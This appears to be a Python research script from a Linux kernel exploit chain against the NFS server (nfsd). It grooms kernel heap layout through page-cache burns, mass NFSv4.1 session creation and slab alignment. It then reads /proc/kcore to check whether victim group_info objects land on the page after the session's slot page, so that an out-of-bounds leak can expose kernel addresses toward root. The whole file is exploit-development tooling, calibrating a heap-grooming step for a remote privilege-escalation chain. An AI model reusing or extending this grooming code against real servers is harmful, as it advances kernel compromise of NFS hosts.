#!/usr/bin/env python3
"""probe_carve.py -- can a burn-in put the victim's group_info page at
slot_page+1?  (kcore oracle; lab instrument, decides the zero-oracle lock)

Why this file exists
--------------------
The zero-oracle chain needs the session's own 42 kmalloc-64 group_infos in the
physical page right after its kmalloc-96 slot page: for the 0xF60 target the
4096-byte OOB window is 0x59 bytes of the slot page plus 4007 bytes of the
next physical page, so that next page is the only source of kernel heap data
that can carry an absolute address.

experiments/adj_groom.py models the allocator.  In the *scattered* regime
(buddy free_area[0] non-empty) consecutive order-0 pops jump around and the
coincidence is a PFN-density question: measured 2.5-12.5% on inst-2, 0% on
inst-1 and 0/160 cross-VM.  In the *carve* regime (free_area[0] empty, so
every pcp refill is a split of a bigger block) rmqueue_bulk hands out PFN,
PFN+1, PFN+2, ... so consecutive pops are adjacent.

This probe tries to reach carve: burn free_area[0] with page-cache pages, then
drain the nfsd CPU's pcp with 42-slot sessions, then for each victim measure
with /proc/kcore:
    nsp      = how many kmalloc-96 pages its 42 slots occupy (1 = aligned)
    d_gi     = min(group_info page) - (last slot page), in pages
    gi_next  = how many of the 42 group_infos sit on (last slot page)+1
The exploit-relevant event is nsp == 1 and gi_next >= 3 (it can then find and
verify the 0xF60 target from the leak itself).

The burn uses a local file write (in /dev/shm, i.e. tmpfs: an ext4 burn
leaves dirty page cache that has tripped the 5.10 jbd2/blk_flush list BUG on a
hard reset), which is an allocator experiment, not part
of the threat model; a remote attacker's equivalent is NFS WRITE page-cache
allocation.  The alignment/selection also uses kcore, which a blind exploit
cannot read: this file only answers whether the layout is *achievable at all*.

usage: sudo python3 probe_carve.py [host] [port] [burn_mb] [sessions] [probes] [step]
"""
import os
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

VSLOTS = 42
HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
BURN_MB = int(sys.argv[3]) if len(sys.argv) > 3 else 64
NSESS = int(sys.argv[4]) if len(sys.argv) > 4 else 600
NPROBE = int(sys.argv[5]) if len(sys.argv) > 5 else 6
STEP = int(sys.argv[6]) if len(sys.argv) > 6 else 0
WIN_LOCAL = int(os.environ.get("PROBE_WIN_LOCAL", "0x4000000"), 0)
ALIGN = os.environ.get("PROBE_ALIGN", "1") == "1"
ALIGN_CAP = int(os.environ.get("PROBE_ALIGN_CAP", "8000"))
os.environ["AIM_HOST"] = HOST
os.environ["AIM_PORT"] = str(PORT)

import nfs2root_final as F                                       # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import tail_emp as T                                             # noqa: E402
from kcore import KCore                                          # noqa: E402


def log(msg=""):
    print(msg, flush=True)


def slabs(name):
    try:
        with open("/sys/kernel/slab/%s/slabs" % name) as fh:
            return int(fh.read().split()[0])
    except OSError:
        return -1


def memfree():
    try:
        for line in open("/proc/meminfo"):
            if line.startswith("MemFree:"):
                return int(line.split()[1])
    except OSError:
        pass
    return -1


def ram_segs(kc):
    """direct-map PT_LOADs (the vmemmap reservation is ~128 GiB, excluded)."""
    out = []
    for lo, hi, off in kc.segs:
        if not (0xffff800000000000 <= lo < 0xffffc00000000000):
            continue
        if hi - lo > 0x800000000:            # > 32 GiB: not RAM
            continue
        out.append((lo, hi, off))
    return out


def scan_range(kc, lo, hi, off, sid, chunk=1 << 25):
    addr = lo
    while addr < hi:
        n = min(chunk, hi - addr)
        kc.f.seek(off + (addr - lo))
        try:
            data = kc.f.read(n)
        except OSError:
            addr += n
            continue
        pos = 0
        while True:
            i = data.find(sid, pos)
            if i < 0:
                break
            cand = addr + i - P.SE_SESSIONID
            if cand >= 0xffff800000000000:
                try:
                    sl = [P.k64(kc.read(cand + P.SE_SLOTS + 8 * k, 8), 0)
                          for k in range(VSLOTS)]
                    nx = P.k64(kc.read(cand + P.SE_CONNS, 8), 0)
                except ValueError:
                    sl, nx = [], 0
                if sl and all(P.canon(a) for a in sl):
                    return cand, nx
            pos = i + 1
        addr += n
    return None, None


def find_session(kc, sid, near=None):
    """validated scan; tries a small window around the last hit first."""
    segs = ram_segs(kc)
    if near:
        lo = max(0, near - WIN_LOCAL)
        hi = near + WIN_LOCAL
        for slo, shi, soff in segs:
            a, b = max(lo, slo), min(hi, shi)
            if a < b:
                cand, nx = scan_range(kc, a, b, soff + (a - slo), sid)
                if cand:
                    return cand, nx
    for slo, shi, soff in segs:
        cand, nx = scan_range(kc, slo, shi, soff, sid)
        if cand:
            return cand, nx
    return None, None


class Carve:
    def __init__(self):
        try:
            import resource
            resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
        except Exception:
            pass
        self.nf = T.RPC()
        self.clid = T.exchange_id(self.nf)
        self.carrier, _ = T.create_sess(self.nf, self.clid, 1)
        for i in range(8):
            T.seq(self.nf, self.carrier, i + 1, 0, 0)
        self.sq = 8
        self.burned = 0
        self.last = None
        self.socks = []

    def burn_pages(self, mb):
        log("[*] page-cache burn: %d MB (MemFree %d kB)" % (mb, memfree()))
        t0 = time.time()
        with open("/dev/shm/carve.burn", "wb", buffering=0) as fh:
            blk = b"\xa5" * (1 << 20)
            for _ in range(mb):
                fh.write(blk)
            fh.flush()
            os.fsync(fh.fileno())
        log("[*] burn done %.2fs, MemFree %d kB" % (time.time() - t0, memfree()))

    def drain_sessions(self, n):
        log("[*] draining %d x %d-slot sessions (slabs96=%d slabs64=%d)"
            % (n, VSLOTS, slabs("kmalloc-96"), slabs("kmalloc-64")))
        t0 = time.time()
        for _ in range(n):
            try:
                T.create_sess(self.nf, self.clid, VSLOTS)
            except RuntimeError as exc:
                log("[!] session creation stopped at %d: %s" % (self.burned, exc))
                return False
            self.burned += 1
            if self.burned % 250 == 0:
                log("[*]   %d sessions, slabs96=%d slabs64=%d MemFree=%d (%.0fs)"
                    % (self.burned, slabs("kmalloc-96"), slabs("kmalloc-64"),
                       memfree(), time.time() - t0))
        return True

    def align96(self):
        """leave kmalloc-96 with zero free objects (newest slab full)."""
        prev = slabs("kmalloc-96")
        n = 0
        while n < ALIGN_CAP:
            T.create_sess(self.nf, self.clid, 1)
            n += 1
            cur = slabs("kmalloc-96")
            if cur > prev:
                break
            prev = cur
        else:
            log("        align96: no new slab after %d fills (slabs=%d)"
                % (n, slabs("kmalloc-96")))
            return
        for _ in range(VSLOTS - 1):
            T.create_sess(self.nf, self.clid, 1)
        log("        align96: %d + %d fill sessions (slabs=%d)"
            % (n, VSLOTS - 1, slabs("kmalloc-96")))

    def conn1(self):
        s = T.RPC()
        self.sq += 1
        st = T.seq(s, self.carrier, self.sq, 0, 0)[0]
        if st != 0:
            s.close()
            return False
        self.socks.append(s)
        return True

    def align64(self):
        """leave kmalloc-64 with zero free objects."""
        prev = slabs("kmalloc-64")
        n = 0
        while n < 4 * 64:
            if not self.conn1():
                return
            n += 1
            if slabs("kmalloc-64") > prev:
                break
        for _ in range(63):
            if not self.conn1():
                return
        log("        align64: %d + 63 conns (slabs=%d)"
            % (n, slabs("kmalloc-64")))

    def probe(self, kc, tag):
        t0 = time.time()
        if ALIGN:
            self.align96()
            self.align64()
        sid, _ = T.create_sess(self.nf, self.clid, VSLOTS)
        sess, conn = find_session(kc, sid, self.last)
        if not sess:
            log("    [%s] session not found in kcore" % tag)
            return None
        self.last = sess
        m0 = T.map_slots(kc, sess, VSLOTS)
        sp0 = sorted({s["page"] for s in m0})
        primed = T.prime(self.nf, sid, VSLOTS,
                         uid0=5000 + 64 * (self.burned % 100), gid0=7000)
        m = T.map_slots(kc, sess, VSLOTS)
        sp = sorted({s["page"] for s in m})
        gp = {}
        for s in m:
            if s["gi"]:
                gp[s["gi"] & ~0xFFF] = gp.get(s["gi"] & ~0xFFF, 0) + 1
        ngis = sum(gp.values())
        pmax = sp[-1]
        d_gi = (min(gp) - pmax) // 0x1000 if gp else None
        d_conn = ((conn or 0) & ~0xFFF) - pmax >> 12 if conn else None
        gent = gp.get(pmax + 0x1000, 0)
        gmax = max(gp, key=lambda p: gp[p]) if gp else None
        best = max(gp.values()) if gp else 0
        d_best = (gmax - pmax) // 0x1000 if gmax else None
        log("    [%s] nsp=%d(%d/%d) d_best=%s best=%-2d gi_next=%-2d gp=%d "
            "conn_page=%s d_conn=%s primed=%d %.2fs"
            % (tag, len(sp0), len(sp0), len(sp), d_best, best, gent, len(gp),
               ("%#x" % (conn & ~0xFFF)) if conn else "-", d_conn, primed,
               time.time() - t0))
        if gp:
            log("        slot pages: %s"
                % " ".join("%#x(%d)" % (p, sum(1 for s in m
                                               if s["page"] == p))
                           for p in sp))
            log("        sess=%#x (d_sess=%d) gi pages:   %s"
                % (sess, ((sess & ~0xFFF) - pmax) // 0x1000,
                   " ".join("%#x(%d)" % (p, c) for p, c in sorted(gp.items()))))
            if d_best is not None and 0 < d_best <= 32:
                gap = [kc.read(pmax + 0x1000 * k, 0x30) for k in range(1, d_best)]
                log("        gap pages: %s"
                    % " | ".join(d[:16].hex() for d in gap))
        return dict(tag=tag, nsp=len(sp0), d_gi=d_gi, d_best=d_best,
                    gi_next=gent, best=best, gp=len(gp), d_conn=d_conn,
                    primed=primed)


def main():
    log("[*] probe_carve host=%s:%d burn=%dMB sessions=%d probes=%d step=%d"
        % (HOST, PORT, BURN_MB, NSESS, NPROBE, STEP))
    c = Carve()
    kc = KCore()
    log("[*] ram segments: %s"
        % ", ".join("%#x-%#x" % (a, b) for a, b, _ in ram_segs(kc)))
    if BURN_MB:
        c.burn_pages(BURN_MB)
    if NSESS:
        c.drain_sessions(NSESS)
    rows = []
    for k in range(NPROBE):
        r = c.probe(kc, "p%02d" % k)
        if r:
            rows.append(r)
        if STEP:
            c.drain_sessions(STEP)
    ok = [r for r in rows if r["nsp"] == 1 and r["d_best"] == 1]
    half = [r for r in rows if r["d_best"] == 1]
    log("[=] probes=%d hit(nsp=1,d_best=1)=%d  d_best=1 any=%d  sessions=%d"
        % (len(rows), len(ok), len(half), c.burned))
    for r in rows:
        log("    %-4s nsp=%d d_best=%-5s best=%-2d gi_next=%-2d gp=%d d_conn=%s"
            % (r["tag"], r["nsp"], r["d_best"], r["best"], r["gi_next"],
               r["gp"], r["d_conn"]))
    return 0 if rows else 5


if __name__ == "__main__":
    sys.exit(main())
